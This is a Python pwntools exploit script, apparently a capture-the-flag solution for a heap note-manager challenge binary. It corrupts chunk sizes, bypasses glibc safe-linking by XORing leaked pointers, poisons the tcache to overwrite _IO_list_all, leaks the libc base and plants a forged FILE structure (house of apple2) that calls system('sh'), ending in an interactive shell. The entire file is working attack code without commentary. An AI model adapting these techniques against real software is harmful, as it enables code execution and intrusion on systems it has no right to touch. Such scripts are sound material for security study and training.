#!/usr/bin/env python3
from pwn import *

if os.environ.get("TMUX"):
    context.terminal = ["tmux", "splitw", "-h", "-l", "65%"]
else:
    context.terminal = "wt.exe -w 0 sp -p kali-linux -- wsl --cd".split() + [os.getcwd()]
context.encoding = "utf-8"

def start(argv=None, *a, local=None, remote=None, debug=None, **kw):
    argv = argv or [exe.path]
    local, remote, debug = local or {}, remote or {}, debug or {}

    if args.LOCAL and args.GDB:
        p = gdb.debug(argv, gdbscript=gdbscript, *a, **debug, **kw)
    elif args.LOCAL:
        p = process(argv, *a, **local, **kw)
    else:
        p = connect(host, port, *a, **remote, **kw)
    if args.GDB and not args.LOCAL:
        pid = int(subprocess.check_output(["pgrep", "chall"]))
        sysroot = f"/proc/{pid}/root"
        attach(pid, gdbscript=gdbscript, sysroot=sysroot, exe="chall", *a, **debug, **kw)

    return p

gdbscript = """
b main
c
"""

host, port = args.HOST or "localhost", args.PORT or 1337
exe = context.binary = ELF(args.EXE or "./chall_patched", False)
libc = ELF("./libc.so.6", False)

p = start()
# context.log_level = 'debug'

def menu(x):
    p.sendlineafter(b'> ', str(x).encode())

def add(length, data=b''):
    menu(1)
    p.sendlineafter(b'th> ', str(length).encode())
    p.sendafter(b'ta> ', data.ljust(length, b'\0')[:length])

def delete(idx):
    menu(2)
    p.sendlineafter(b'ex> ', str(idx).encode())
    p.recvuntil(f'deleted note {idx}\ncontent: '.encode())
    data = p.recvuntil(b'\n============================', drop=True)
    if data.endswith(b'\n'):
        data = data[:-1]
    return data

def edit(idx, data):
    menu(3)
    p.sendlineafter(b'ex> ', str(idx).encode())
    p.sendlineafter(b'th> ', str(len(data)).encode())
    p.sendafter(b'ta> ', data)

for _ in range(10):
    add(1, b'\0')

d = bytearray(0x80)
d[0x78:0x80] = p64(0x421)
edit(0, bytes(d))

raw_d = delete(3)
key_d = u64(raw_d[:8].ljust(8, b'\0'))
raw_c = delete(2)
enc_d = u64(raw_c[:8].ljust(8, b'\0'))
D = (enc_d ^ key_d) & ~0xf
C = D-0x80
B = D-0x100
E = D+0x80
T = B+0x3a0

edit(8, cyclic(0x20)+p64(C ^ (T >> 12)))
delete(0)
delete(4)
edit(4, p64(T ^ (E >> 12)))
add(0x78, cyclic(0x78))                
add(0x78, cyclic(0x78))                
tp = bytearray(0x80)
tp[0x70:0x78] = p64(0x420)
tp[0x78:0x80] = p64(0x21)
edit(11, bytes(tp))

jp = bytearray(0x40)
jp[0x10:0x18] = p64(0x420)
jp[0x18:0x20] = p64(0x21)
jp[0x38:0x40] = p64(0x21)
edit(9, bytes(jp))

libc_leak = delete(1)
fd = u64(libc_leak[:8].ljust(8, b'\0'))
print(hex(fd))
libc.address = fd-0x204b20
print(hex(libc.address))

from pwncli import IO_FILE_plus_struct

fake_file = B
fsop = IO_FILE_plus_struct().house_of_apple2_execmd_when_exit(
    fake_file,
    libc.sym._IO_wfile_jumps,
    libc.sym.system,
    cmd='sh',
)

fsop = bytearray(fsop)

H = D + 0x180
fsop[0x88:0x90] = p64(H)
delete(5)
delete(6)
io_list_all = libc.sym['_IO_list_all']
edit(6, p64(io_list_all ^ (H >> 12)))
add(1, b'\0')
add(8, p64(fake_file))
edit(6, b'\0' * 0x30)

edit(0, b'\0' * 0x78)
edit(1, fsop[:0x88])
edit(2, fsop[0x80:])

p.sendlineafter(b'> ', b'67')
p.interactive()
